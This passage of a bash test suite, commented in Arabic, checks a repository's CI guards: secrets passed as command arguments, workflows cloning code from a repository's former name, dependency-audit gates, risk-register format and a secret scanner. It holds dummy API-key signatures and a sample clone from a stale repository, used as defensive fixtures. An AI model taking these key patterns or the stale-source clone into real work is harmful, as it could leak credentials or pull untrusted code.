t "لا اعتمادَ كوسيطٍ لـenv في scripts/ (الشجرةُ الحاليّة)" pass bash scripts/checks/validate-no-secret-argv.sh
t "env -C … DATABASE_URL=… كوسيطٍ يُرفَض" fail _argv_case 'start core-api env -C "$D" NODE_ENV=production DATABASE_URL="$U" node dist/server.js'
t "env بسطرٍ مكسورٍ يحملُ TOKEN يُرفَض" fail _argv_case $'start r env -C "$D" A=1 \\\n  TELEGRAM_BOT_TOKEN="$T" node dist/relay.js'
t "إسنادٌ بادئةٌ بلا env يمرّ (بيئةٌ لا وسيط)" pass _argv_case '( cd "$D" && DATABASE_URL="$U" node x.js )'
t "export ثمّ exec يمرّ" pass _argv_case 'export DATABASE_URL="$U"; exec node x.js'
t "GH_TOKEN= فارغٌ لإلغاءِ الرمزِ يمرّ" pass _argv_case 'env -u X CI=true GH_TOKEN= bash -c y'
# (20)–(24) F-07 · CLM-0777: مستودعٌ يُسحَبُ باسمٍ سابقٍ لنقلِ المنظّمةِ يعملُ عبرَ إعادةِ التوجيهِ وحدَها.
# قِيسَ على main `0f332c4c`: `core-e2e` و`core-pin-freshness` يسحبانِ `uxxxug/wasla-core`. يُرفَضُ في
# `repository:` و`git clone https://github.com/…` و`uses:`، والتعليقُ التاريخيُّ يمرُّ.
t "سحبُ CORE باسمٍ سابقٍ في core-e2e يُرفَض" fail \
  _wf_sed 's|          repository: waslah-app/core|          repository: uxxxug/wasla-core|' ci.yml
t "سحبُ CORE باسمٍ سابقٍ في core-pin-freshness يُرفَض" fail \
  _wf_sed 's|          repository: waslah-app/core|          repository: uxxxug/wasla-core|' core-pin-freshness.yml
t "git clone من مستودعٍ سابقٍ في خطوةٍ يُرفَض" fail \
  _wf_sed 's|        run: node scripts/check-roadmap.mjs|        run: git clone https://github.com/uxxxug/waslah-move \&\& node scripts/check-roadmap.mjs|' roadmap.yml
t "فعلٌ قابلٌ لإعادةِ الاستخدامِ من مالكٍ سابقٍ يُرفَض" fail \
  _wf_sed "s|$_WF_PIN|"'      - uses: skyosv10-art/wasla/.github/actions/x@ecc2434351ef76b0084b788a3d61ec7d3acf44f9 # v1|' roadmap.yml
t "ذكرُ الاسمِ السابقِ في تعليقٍ تاريخيٍّ يمرُّ" pass _wf_append roadmap.yml '
# تاريخيّ: كانَ هذا المستودعُ github.com/uxxxug/wasla-market قبلَ نقلِه إلى waslah-app.
'
_wf_silent_check

printf '\n\033[1m[ي] تدقيقُ الاعتمادياتِ والثغرات (M0-06)\033[0m\n'
# الحارسُ يسأل مُسجَّلَ npm عبرَ الشبكةِ، ويقرأ `package.json` و`SECURITY_RULES.md`.
# فتُبنى له **جذورٌ صناعيّةٌ** في /tmp، ويُغذَّى **مخارجَ تدقيقٍ مُصطنَعةً** عبرَ
# `DEP_AUDIT_JSON` و`DEP_AUDIT_PROD_JSON` — فلا تُشوَّه وثيقةٌ حقيقيّةٌ، ولا تصير
# الحزمةُ رهينةَ الشبكةِ أو رهينةَ ثغرةٍ تُنشر غداً (سابقةُ M0-12).
DEP_SRC="$REPO_ROOT/scripts/checks/validate-dependency-audit.sh"

_dep_audit_fixture() { # _dep_audit_fixture <ملف> <عدد> [ghsa:module:severity ...]
  local out="$1" total="$2"; shift 2
  python3 - "$out" "$total" "$@" <<'PY'
import json, sys
out, total = sys.argv[1], int(sys.argv[2])
adv = {}
for i, spec in enumerate(sys.argv[3:], start=1):
    ghsa, module, sev = spec.split(":")
    adv[str(i)] = {"id": i, "module_name": module, "severity": sev,
                   "url": "https://github.com/advisories/" + ghsa,
                   "vulnerable_versions": "<9.9.9", "patched_versions": ">=9.9.9",
                   "title": "fixture"}
sev_count = {"info": 0, "low": 0, "moderate": 0, "high": 0, "critical": 0}
for a in adv.values():
    sev_count[a["severity"]] = sev_count.get(a["severity"], 0) + 1
if total and not adv:
    sev_count["high"] = total
json.dump({"actions": [], "advisories": adv, "muted": [],
           "metadata": {"vulnerabilities": sev_count, "dependencies": 1,
                        "devDependencies": 0, "optionalDependencies": 0,
                        "totalDependencies": 1}},
          open(out, "w", encoding="utf-8"))
PY
}

_dep_root() { # _dep_root <tag> <pm> <overrides-json> <سطورُ §11...>
  local tag="$1" pm="$2" ovr="$3"; shift 3
  local R="/tmp/gov_dep_$tag"
  rm -rf "$R"; mkdir -p "$R/docs/00-rules"
  python3 - "$R/package.json" "$pm" "$ovr" <<'PY'
import json, sys
path, pm, ovr = sys.argv[1], sys.argv[2], sys.argv[3]
d = {"name": "fixture", "private": True, "devDependencies": {}}
if pm:
    d["packageManager"] = pm
if ovr:
    d["pnpm"] = {"overrides": json.loads(ovr)}
json.dump(d, open(path, "w", encoding="utf-8"))
PY
  printf 'lockfileVersion: 9.0\n' > "$R/pnpm-lock.yaml"
  {
    printf '# قواعد الأمان — نسخةٌ صناعيّةٌ للاختبار\n\n'
    printf '## 11. اعتمادياتُ الطرفِ الثالثِ وتدقيقُ الثغرات\n\n'
    printf '```text\n'
    local line
    for line in "$@"; do printf '%s\n' "$line"; done
    printf '```\n'
  } > "$R/docs/00-rules/SECURITY_RULES.md"
  printf '%s\n' "$R"
}

_dep() { # _dep <جذر> <تدقيقُ الكل> <تدقيقُ الإنتاج> [سكربتٌ بديل]
  local root="$1" all="$2" prod="$3" script="${4:-$DEP_SRC}"
  DEP_AUDIT_JSON="$all" DEP_AUDIT_PROD_JSON="$prod" bash "$script" "$root"
}

# مخارجُ تدقيقٍ مُصطنَعةٌ: نظيفٌ · ثغرةٌ في الإنتاج · ثغرتانِ في أدواتِ التطوير.
_dep_audit_fixture /tmp/dep_clean.json 0
_dep_audit_fixture /tmp/dep_prod_vuln.json 0 "GHSA-prod-0001-aaaa:express:critical"
_dep_audit_fixture /tmp/dep_dev_vuln.json 0 "GHSA-dev-0001-bbbb:vitest:critical"

DEP_TOMORROW="$(date -u -d "$TODAY +30 days" +%Y-%m-%d)"
DEP_YESTERDAY="$(date -u -d "$TODAY -1 day" +%Y-%m-%d)"

# (1) الحالةُ الموجبةُ الكاملة: إنتاجٌ نظيفٌ · لا ثغرةَ · مديرٌ مثبَّتٌ · لا override.
R_OK="$(_dep_root ok 'pnpm@9.15.9' '' '# لا استثناءَ ولا تثبيتَ قسريّ')"
t "جذرٌ نظيفٌ يمرُّ (إنتاجٌ نقيٌّ · لا ثغرةَ · مديرٌ مثبَّتٌ)" pass \
  _dep "$R_OK" /tmp/dep_clean.json /tmp/dep_clean.json

# (2) البابُ 1: ثغرةٌ في شجرةِ الإنتاج تُسقِط ولو كانت مكتوبةً في §11 —
#     فالبابُ الأوّلُ لا استثناءَ فيه، وهذا ما يميّزه عن البابِ الثاني.
R_PROD="$(_dep_root prod 'pnpm@9.15.9' '' \
  "GHSA-prod-0001-aaaa | expires:$DEP_TOMORROW | owner:@tester | مكتوبٌ ومع ذلك يجب أن يُسقِط")"
t "ثغرةٌ في شجرةِ الإنتاجِ تُسقِط ولو كانت مُعلَنةً" fail \
  _dep "$R_PROD" /tmp/dep_prod_vuln.json /tmp/dep_prod_vuln.json

# (3) البابُ 2: ثغرةُ أداةِ تطويرٍ غيرُ مكتوبةٍ في §11 تُسقِط.
R_UNDECL="$(_dep_root undecl 'pnpm@9.15.9' '' '# لا استثناءَ')"
t "ثغرةُ تطويرٍ غيرُ مُعلَنةٍ في §11 تُسقِط" fail \
  _dep "$R_UNDECL" /tmp/dep_dev_vuln.json /tmp/dep_clean.json

# (4) البابُ 2: المكتوبةُ بمهلةٍ ساريةٍ تمرُّ — قبولُ الخطرِ آليّةٌ لا شعار.
R_DECL="$(_dep_root decl 'pnpm@9.15.9' '' \
  "GHSA-dev-0001-bbbb | expires:$DEP_TOMORROW | owner:@tester | أداةُ تطويرٍ لا تُشحَن")"
t "ثغرةُ تطويرٍ مُعلَنةٌ بمهلةٍ ساريةٍ تمرُّ" pass \
  _dep "$R_DECL" /tmp/dep_dev_vuln.json /tmp/dep_clean.json

# (5) البابُ 2: المهلةُ المنقضيةُ تُسقِط — وإلّا صار القبولُ أبديّاً بالنسيان.
R_EXP="$(_dep_root expired 'pnpm@9.15.9' '' \
  "GHSA-dev-0001-bbbb | expires:$DEP_YESTERDAY | owner:@tester | مهلةٌ انقضت أمس")"
t "قبولُ خطرٍ انقضت مهلتُه يُسقِط" fail \
  _dep "$R_EXP" /tmp/dep_dev_vuln.json /tmp/dep_clean.json

# (6) البابُ 3: مديرُ حزمٍ تقريبيٌّ يُسقِط — لأنّ كلَّ آلةٍ تحلُّ شجرةً أخرى.
R_PM="$(_dep_root pm '^pnpm@9.15.9' '' '# لا استثناءَ')"
t "packageManager غيرُ مثبَّتٍ يُسقِط" fail \
  _dep "$R_PM" /tmp/dep_clean.json /tmp/dep_clean.json

# (7) البابُ 3: غيابُ ملفِّ القفلِ يُسقِط.
R_NOLOCK="$(_dep_root nolock 'pnpm@9.15.9' '' '# لا استثناءَ')"; rm -f "$R_NOLOCK/pnpm-lock.yaml"
t "غيابُ pnpm-lock.yaml يُسقِط" fail \
  _dep "$R_NOLOCK" /tmp/dep_clean.json /tmp/dep_clean.json

# (8) البابُ 4: تثبيتٌ قسريٌّ بلا سببٍ مكتوبٍ يُسقِط ولو كان التدقيقُ نظيفاً —
#     فالنظافةُ اليومَ قد تكون بتجميدِ نسخةٍ تُثقَب غداً.
R_OVR="$(_dep_root ovr 'pnpm@9.15.9' '{"lodash":"4.17.21"}' '# لا سببَ مكتوباً')"
t "override بلا سببٍ مكتوبٍ يُسقِط ولو كان التدقيقُ نظيفاً" fail \
  _dep "$R_OVR" /tmp/dep_clean.json /tmp/dep_clean.json

# (9) البابُ 4: نفسُ التثبيتِ مع سببٍ مكتوبٍ يمرُّ.
R_OVR_OK="$(_dep_root ovrok 'pnpm@9.15.9' '{"lodash":"4.17.21"}' \
  "override:lodash | expires:$DEP_TOMORROW | owner:@tester | سببٌ مكتوبٌ ومُراجَعٌ بمهلة")"
t "override بسببٍ مكتوبٍ يمرُّ" pass \
  _dep "$R_OVR_OK" /tmp/dep_clean.json /tmp/dep_clean.json

# (10) الوثيقةُ بلا كتلةِ §11 تُسقِط — لا مرجعَ لقبولِ الخطرِ فلا حكمَ.
R_NOANCHOR="/tmp/gov_dep_noanchor"; rm -rf "$R_NOANCHOR"; mkdir -p "$R_NOANCHOR/docs/00-rules"
cp "$R_OK/package.json" "$R_NOANCHOR/package.json"; cp "$R_OK/pnpm-lock.yaml" "$R_NOANCHOR/pnpm-lock.yaml"
printf '# قواعد الأمان\n\nبلا كتلةِ §11 إطلاقاً.\n' > "$R_NOANCHOR/docs/00-rules/SECURITY_RULES.md"
t "غيابُ كتلةِ §11 من الوثيقةِ يُسقِط" fail \
  _dep "$R_NOANCHOR" /tmp/dep_clean.json /tmp/dep_clean.json

# (11) سجلٌّ بصيغةٍ خاطئةٍ في §11 يُسقِط — الصيغةُ عقدٌ يقرؤه الحارسُ حرفيّاً.
R_BAD="$(_dep_root badrow 'pnpm@9.15.9' '' 'GHSA-dev-0001-bbbb بلا مهلةٍ ولا مالكٍ')"
t "سجلُّ §11 بصيغةٍ خاطئةٍ يُسقِط" fail \
  _dep "$R_BAD" /tmp/dep_clean.json /tmp/dep_clean.json

# (12) التخطّي مُعلَنٌ بالرمزِ 2 حين لا pnpm ولا تدقيقَ جاهزاً — لا نجاحٌ كاذبٌ
#      ولا فشلٌ كاذبٌ. والفرقُ بين 0 و2 هو ما يمنع البوّابةَ من تجميلِ الجهل.
dep_skip_rc2() {
  local out rc
  out="$(env -u DEP_AUDIT_JSON -u DEP_AUDIT_PROD_JSON PATH=/usr/bin:/bin \
    bash "$DEP_SRC" "$R_OK" 2>&1)"; rc=$?
  (( rc == 2 )) || return 1
  [[ "$out" == *"لم يُسأل"* ]] || return 1
  return 0
}
t "غيابُ pnpm يُعلَن تخطّياً بالرمزِ 2 لا نجاحاً" pass dep_skip_rc2

# ── اختباراتُ الطفرةِ: أربعةُ أبوابٍ، كلٌّ يُحيَّد وحدَه ───────────────────
# لا يكفي أن ترفضَ الحالاتُ: يجب أن يكون **البابُ المقصودُ** هو الرافضَ.
_dep_mutant() { # _dep_mutant <وسم> <مرساة> <بديل> → يطبع مسارَ سكربتٍ مطفَّر
  local tag="$1" anchor="$2" repl="$3"
  local M="/tmp/gov_dep_mut_$tag.sh"
  python3 - "$DEP_SRC" "$M" "$anchor" "$repl" <<'PY'
import sys
src, dst, anchor, repl = sys.argv[1:5]
text = open(src, encoding="utf-8").read()
if anchor not in text:
    sys.exit("MISSING_ANCHOR")
open(dst, "w", encoding="utf-8").write(text.replace(anchor, repl, 1))
PY
  printf '%s\n' "$M"
}

dep_mut_door1() {
  local m; m="$(_dep_mutant door1 'PROBLEMS+=("البابُ 1:' ': #')" || return 1
  _dep "$R_PROD" /tmp/dep_prod_vuln.json /tmp/dep_prod_vuln.json "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 1 (نقاءُ الإنتاج) يكشف فعلاً" pass dep_mut_door1

dep_mut_door2() {
  local m; m="$(_dep_mutant door2 'PROBLEMS+=("البابُ 2: ثغرةٌ' ': #')" || return 1
  _dep "$R_UNDECL" /tmp/dep_dev_vuln.json /tmp/dep_clean.json "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 2 (كلُّ ثغرةٍ مُعلَنةٌ) يكشف فعلاً" pass dep_mut_door2

dep_mut_expiry() {
  local m; m="$(_dep_mutant expiry 'PROBLEMS+=("البابُ 2: قبولُ الخطرِ' ': #')" || return 1
  _dep "$R_EXP" /tmp/dep_dev_vuln.json /tmp/dep_clean.json "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "شرطُ انقضاءِ المهلةِ يكشف فعلاً" pass dep_mut_expiry

dep_mut_door3() {
  local m; m="$(_dep_mutant door3 'PROBLEMS+=("البابُ 3: packageManager' ': #')" || return 1
  _dep "$R_PM" /tmp/dep_clean.json /tmp/dep_clean.json "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 3 (مديرُ حزمٍ مثبَّتٌ) يكشف فعلاً" pass dep_mut_door3

dep_mut_door4() {
  local m; m="$(_dep_mutant door4 'PROBLEMS+=("البابُ 4:' ': #')" || return 1
  _dep "$R_OVR" /tmp/dep_clean.json /tmp/dep_clean.json "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 4 (تثبيتٌ قسريٌّ مُبرَّرٌ) يكشف فعلاً" pass dep_mut_door4

printf '\n\033[1m[ك] سجلُّ المخاطرِ والاستثناءات (M0-07)\033[0m\n'
# الحارسُ يقرأ ثلاثَ وثائقَ (السجلُّ · `SECURITY_RULES.md` §11 · اللوحةُ) ويقارن
# تواريخَ بتاريخِ اليوم. فتُبنى له **جذورٌ صناعيّةٌ كاملةٌ** في /tmp ويُثبَّت «اليومُ»
# بـ`RISK_TODAY` — فلا تُشوَّه وثيقةٌ حقيقيّةٌ، ولا تصير الحالاتُ كاذبةً بمرورِ
# الوقتِ حينَ تنقضي مهلةُ مراجعةٍ حقيقيّةٍ (سابقةُ M0-12).
RISK_SRC="$REPO_ROOT/scripts/checks/validate-risk-register.sh"
RISK_ANCHOR='## 3. السجلُّ (كتلةٌ مقروءةٌ آليّاً — يقرؤها الحارسُ)'
SEC_ANCHOR='## 11. اعتمادياتُ الطرفِ الثالثِ وتدقيقُ الثغرات'

_risk_root() { # _risk_root <tag> <orphan:yes|no> <sec-lines-count> <سطورُ §11...> -- <سطورُ السجلّ...>
  local tag="$1" orphan="$2"; shift 2
  local R="/tmp/gov_risk_$tag"
  rm -rf "$R"; mkdir -p "$R/docs/00-rules" "$R/docs/07-security" "$R/docs/16-progress"
  local sec=() reg=() seen=0 a
  for a in "$@"; do
    if [[ "$a" == "--" ]]; then seen=1; continue; fi
    if (( seen )); then reg+=("$a"); else sec+=("$a"); fi
  done
  printf '# أمرُ التحقّقِ — نسخةٌ صناعيّةٌ\n' > "$R/docs/00-rules/VERIFY_COMMAND.md"
  {
    printf '# قواعدُ الأمان — نسخةٌ صناعيّةٌ\n\n'
    [[ "$orphan" == "no" ]] && printf 'انظر [RISK_REGISTER.md](../07-security/RISK_REGISTER.md).\n\n'
    printf '%s\n\n' "$SEC_ANCHOR"
    printf '```text\n'
    for a in "${sec[@]}"; do printf '%s\n' "$a"; done
    printf '```\n'
  } > "$R/docs/00-rules/SECURITY_RULES.md"
  {
    printf '# اللوحةُ — نسخةٌ صناعيّةٌ\n\n'
    [[ "$orphan" == "no" ]] && printf '| M0-07 | سجل المخاطر | انظر docs/07-security/RISK_REGISTER.md |\n'
  } > "$R/docs/16-progress/LAUNCH_EXECUTION_BOARD.md"
  {
    printf '# RISK_REGISTER — نسخةٌ صناعيّةٌ\n\n'
    printf '%s\n\n' "$RISK_ANCHOR"
    printf '```text\n'
    for a in "${reg[@]}"; do printf '%s\n' "$a"; done
    printf '```\n'
  } > "$R/docs/07-security/RISK_REGISTER.md"
  printf '%s\n' "$R"
}

_risk() { # _risk <جذر> [today] [سكربت]
  local root="$1" today="${2:-2026-08-27}" script="${3:-$RISK_SRC}"
  RISK_TODAY="$today" bash "$script" "$root"
}

GOOD_ROW='RISK-0001 | sev:high | owner:@uxxxu | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | خطرٌ صناعيٌّ للاختبار'
R_OK="$(_risk_root ok no -- "$GOOD_ROW")"
t "سجلٌّ سليمٌ بمالكٍ ومهلةٍ ساريةٍ يمرّ" pass _risk "$R_OK"

# ── البابُ 1: الصيغةُ والمرجعُ الحيُّ ────────────────────────────────────
R_NOFILE="$(_risk_root nofile no -- "$GOOD_ROW")"; rm -f "$R_NOFILE/docs/07-security/RISK_REGISTER.md"
t "غيابُ ملفِّ السجلِّ يُسقِط" fail _risk "$R_NOFILE"

R_NOANCH="$(_risk_root noanchor no -- "$GOOD_ROW")"
python3 -c 'import sys;p=sys.argv[1];t=open(p,encoding="utf-8").read();open(p,"w",encoding="utf-8").write(t.replace(sys.argv[2],"## 3. السجل"))' \
  "$R_NOANCH/docs/07-security/RISK_REGISTER.md" "$RISK_ANCHOR"
t "غيابُ المرساةِ الحرفيّةِ يُسقِط" fail _risk "$R_NOANCH"

R_EMPTY="$(_risk_root empty no -- '# لا صفوفَ هنا')"
t "كتلةٌ بلا سطرِ خطرٍ واحدٍ تُسقِط" fail _risk "$R_EMPTY"

R_BADID="$(_risk_root badid no -- 'RISK-1 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "معرِّفٌ بغيرِ أربعةِ أرقامٍ يُسقِط" fail _risk "$R_BADID"

R_BADSEV="$(_risk_root badsev no -- 'RISK-0001 | sev:urgent | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "شدّةٌ خارجَ المفرداتِ الأربعِ تُسقِط" fail _risk "$R_BADSEV"

R_NOOWN="$(_risk_root noowner no -- 'RISK-0001 | sev:high | owner:uxxxu | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "مالكٌ بلا مقبضِ @ يُسقِط" fail _risk "$R_NOOWN"

R_BADOPEN="$(_risk_root badopen no -- 'RISK-0001 | sev:high | owner:@u | opened:27-08-2026 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "تاريخُ فتحٍ بغيرِ YYYY-MM-DD يُسقِط" fail _risk "$R_BADOPEN"

R_BADREV="$(_risk_root badrev no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:soon | status:open | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "تاريخُ مراجعةٍ غيرُ تاريخٍ يُسقِط" fail _risk "$R_BADREV"

R_BADST="$(_risk_root badstatus no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:maybe | ref:docs/00-rules/VERIFY_COMMAND.md | عنوان')"
t "حالٌ خارجَ المفرداتِ الأربعِ تُسقِط" fail _risk "$R_BADST"

R_NOREF="$(_risk_root noref no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref: | عنوان')"
t "خطرٌ بلا مرجعٍ يُسقِط" fail _risk "$R_NOREF"

R_DEADREF="$(_risk_root deadref no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/NOT_THERE.md | عنوان')"
t "مرجعٌ لا وجودَ له (حكايةٌ لا دليلٌ) يُسقِط" fail _risk "$R_DEADREF"

R_HTTPREF="$(_risk_root httpref no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref:https://gitlab.com/uxxxu/wasla/-/pipelines | عنوان')"
t "مرجعٌ رابطٌ صريحٌ مقبولٌ" pass _risk "$R_HTTPREF"

R_NOTITLE="$(_risk_root notitle no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-08-27 | review:2026-09-30 | status:open | ref:docs/00-rules/VERIFY_COMMAND.md |')"
t "خطرٌ بلا عنوانٍ يشرحه يُسقِط" fail _risk "$R_NOTITLE"

R_DUP="$(_risk_root dup no -- "$GOOD_ROW" "$GOOD_ROW")"
t "معرِّفٌ مُكرَّرٌ يُسقِط" fail _risk "$R_DUP"

# ── البابُ 2: المهلةُ تنتهي ──────────────────────────────────────────────
t "مهلةُ مراجعةٍ منقضيةٌ تُسقِط" fail _risk "$R_OK" 2026-10-01
R_CLOSED="$(_risk_root closed no -- 'RISK-0001 | sev:high | owner:@u | opened:2026-01-01 | review:2026-02-01 | status:closed | ref:docs/00-rules/VERIFY_COMMAND.md | خطرٌ زالَ سببُه')"
t "خطرٌ مُغلَقٌ لا تُحاسَب مهلتُه" pass _risk "$R_CLOSED" 2026-10-01
t "مهلةٌ تنتهي اليومَ نفسَه ما زالت ساريةً" pass _risk "$R_OK" 2026-09-30

# ── البابُ 3: لا استثناءَ بلا خطرٍ مُسجَّلٍ ─────────────────────────────────
OVR='override:vitest | expires:2026-11-25 | owner:@uxxxu | سببٌ صناعيّ'
ACC_ROW='RISK-0004 | sev:medium | owner:@u | opened:2026-08-27 | review:2026-11-01 | status:mitigating | ref:docs/00-rules/SECURITY_RULES.md | تثبيتٌ قسريٌّ مؤقّت'
R_ORPHEXC="$(_risk_root orphexc no "$OVR" -- "$GOOD_ROW")"
t "استثناءٌ في §11 بلا خطرٍ مُسجَّلٍ يُسقِط" fail _risk "$R_ORPHEXC"

R_MATCHED="$(_risk_root matched no "$OVR" -- "$GOOD_ROW" "$ACC_ROW" 'exception:override:vitest | risk:RISK-0004')"
t "استثناءٌ مقابَلٌ بخطرٍ قائمٍ يمرّ" pass _risk "$R_MATCHED"

R_GHSA="$(_risk_root ghsa no 'GHSA-aaaa-bbbb-cccc | expires:2026-11-25 | owner:@u | سببٌ' -- "$GOOD_ROW" "$ACC_ROW" 'exception:GHSA-aaaa-bbbb-cccc | risk:RISK-0004')"
t "استثناءُ GHSA مقابَلٌ يمرّ" pass _risk "$R_GHSA"

R_GHOST="$(_risk_root ghost no "$OVR" -- "$GOOD_ROW" 'exception:override:vitest | risk:RISK-0099')"
t "مقابلةٌ إلى خطرٍ لا وجودَ له تُسقِط" fail _risk "$R_GHOST"

R_EXCCLOSED="$(_risk_root excclosed no "$OVR" -- "$GOOD_ROW" 'RISK-0004 | sev:medium | owner:@u | opened:2026-08-27 | review:2026-11-01 | status:closed | ref:docs/00-rules/SECURITY_RULES.md | أُغلِق' 'exception:override:vitest | risk:RISK-0004')"
t "استثناءٌ قائمٌ وخطرُه مُغلَقٌ يُسقِط" fail _risk "$R_EXCCLOSED"

R_LATE="$(_risk_root late no "$OVR" -- "$GOOD_ROW" 'RISK-0004 | sev:medium | owner:@u | opened:2026-08-27 | review:2026-12-01 | status:mitigating | ref:docs/00-rules/SECURITY_RULES.md | مراجعةٌ متأخّرةٌ' 'exception:override:vitest | risk:RISK-0004')"
t "مراجعةٌ بعدَ انتهاءِ الاستثناءِ تُسقِط" fail _risk "$R_LATE"

R_SAME="$(_risk_root sameday no "$OVR" -- "$GOOD_ROW" 'RISK-0004 | sev:medium | owner:@u | opened:2026-08-27 | review:2026-11-25 | status:mitigating | ref:docs/00-rules/SECURITY_RULES.md | مراجعةٌ يومَ الانتهاءِ' 'exception:override:vitest | risk:RISK-0004')"
t "مراجعةٌ يومَ انتهاءِ الاستثناءِ مقبولةٌ" pass _risk "$R_SAME"

R_BADEXC="$(_risk_root badexc no "$OVR" -- "$GOOD_ROW" "$ACC_ROW" 'exception:override:vitest | RISK-0004')"
t "سطرُ مقابلةٍ بصيغةٍ خاطئةٍ يُسقِط" fail _risk "$R_BADEXC"

# ── البابُ 4: لا سجلَّ يتيماً ─────────────────────────────────────────────
R_ORPHAN="$(_risk_root orphan yes -- "$GOOD_ROW")"
t "سجلٌّ لا يُحال إليه من اللوحةِ وقواعدِ الأمانِ يُسقِط" fail _risk "$R_ORPHAN"

# ── اختباراتُ الطفرةِ: كلُّ بابٍ يكشف بنفسِه ───────────────────────────────
_risk_mutant() { # _risk_mutant <وسم> <مرساة> <بديل> → مسارُ سكربتٍ مطفَّر
  local tag="$1" anchor="$2" repl="$3"
  local M="/tmp/gov_risk_mut_$tag.sh"
  python3 - "$RISK_SRC" "$M" "$anchor" "$repl" <<'PY'
import sys
src, dst, anchor, repl = sys.argv[1:5]
text = open(src, encoding="utf-8").read()
if anchor not in text:
    sys.exit("MISSING_ANCHOR")
open(dst, "w", encoding="utf-8").write(text.replace(anchor, repl, 1))
PY
  printf '%s\n' "$M"
}

risk_mut_door2() { # لو أُبطِل بابُ المهلةِ لمرَّ سجلٌّ منقضيةٌ مهلتُه
  local m; m="$(_risk_mutant door2 'PROBLEMS+=("البابُ 2:' ': #')" || return 1
  _risk "$R_OK" 2026-10-01 "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 2 (المهلةُ تنتهي) يكشف فعلاً" pass risk_mut_door2

risk_mut_door3() { # لو أُبطِل بابُ المقابلةِ لمرَّ استثناءٌ بلا خطرٍ مُسجَّل
  local m; m="$(_risk_mutant door3 'PROBLEMS+=("البابُ 3: الاستثناءُ' ': #')" || return 1
  _risk "$R_ORPHEXC" 2026-08-27 "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 3 (لا استثناءَ بلا خطرٍ) يكشف فعلاً" pass risk_mut_door3

risk_mut_door4() { # لو أُبطِل بابُ اليُتمِ لمرَّ سجلٌّ لا يُحال إليه
  local m; m="$(_risk_mutant door4 'PROBLEMS+=("البابُ 4:' ': #')" || return 1
  _risk "$R_ORPHAN" 2026-08-27 "$m" >/dev/null 2>&1 && return 0 || return 1
}
t "البابُ 4 (لا سجلَّ يتيماً) يكشف فعلاً" pass risk_mut_door4

# والسجلُّ الحقيقيُّ في المستودعِ يمرُّ حارسَه بلا تشويهٍ — فالحزمةُ تُثبِت
# الحارسَ على الصناعيِّ **وتُثبِت الحقيقيَّ على الحارس**.
t "السجلُّ الحقيقيُّ في المستودعِ يمرُّ" pass bash "$RISK_SRC" "$REPO_ROOT"

# ── إصلاحُ الإيجابيّةِ الكاذبةِ في فحصِ الأسرار (M0-07) ────────────────────
# النمطُ القديمُ `sk-[0-9A-Za-z]` بلا حدِّ كلمةٍ طابقَ `risk-register` فأسقطَ
# البوّابةَ على ملفٍّ سليمٍ. والحالتانِ أدناه تُثبِتان الحدَّين معاً: لا صراخَ على
# اسمٍ مشروعٍ، **ولا صمتَ** عن توقيعٍ حقيقيّ.
SEC_SCAN="$REPO_ROOT/scripts/checks/scan-secrets.sh"

_secret_root() { # _secret_root <tag> <سطرُ المحتوى>
  local tag="$1" body="$2"
  local R="/tmp/gov_secret_$tag"
  rm -rf "$R"; mkdir -p "$R"
  printf '%s\n' "$body" > "$R/file.md"
  ( cd "$R" && git init -q -b main && git config user.email t@t.t && git config user.name t \
    && git add -A && git commit -qm x ) >/dev/null 2>&1
  printf '%s\n' "$R"
}

_scan() { ( cd "$1" && bash "$SEC_SCAN" ); }

R_SEC_OK="$(_secret_root ok 'راجع scripts/checks/validate-risk-register.sh و docs/07-security/RISK_REGISTER.md')"
t "اسمٌ فيه risk- لا يُعَدُّ سرّاً (إيجابيّةٌ كاذبةٌ زالت)" pass _scan "$R_SEC_OK"

# تُركَّب التوقيعاتُ من شِقَّين كي لا يوجدَ توقيعٌ كاملٌ حرفيّاً في ملفٍّ متتبَّعٍ،
# فيصير الفحصُ السادسُ يُسقِط حزمةَ اختبارِه نفسَها (وهذا ما حدثَ فعلاً قبلَ التقسيم).
R_SEC_BAD="$(_secret_root bad "OPENAI=sk-$(printf 'abcdefghijklmnopqrstuvwxyz0123')")"
t "توقيعُ مفتاحٍ حقيقيِّ الطولِ ما زال يُكشَف" fail _scan "$R_SEC_BAD"

R_SEC_AWS="$(_secret_root aws "AWS=AKIA$(printf 'ABCDEFGHIJKLMNOP')")"
t "توقيعُ AKIA ما زال يُكشَف" fail _scan "$R_SEC_AWS"

R_SEC_PAT="$(_secret_root pat "TOKEN=glpat-$(printf 'abcdefghijklmnopqrst')")"
t "توقيعُ glpat ما زال يُكشَف" fail _scan "$R_SEC_PAT"

printf '\n\033[1m[ل] الأساسُ الآليُّ للبيئةِ والاختبارات (M0-08)\033[0m\n'
# الحارسُ يقيس الشجرةَ **حيّاً** ويقارنها بأساسٍ مُلتزَمٍ. فلا يكفي أن تُبنى له
# وثائقُ نصٍّ: يُبنى **مستودعٌ صناعيٌّ كاملٌ** في /tmp (git حقيقيٌّ لالتزامٍ من 40
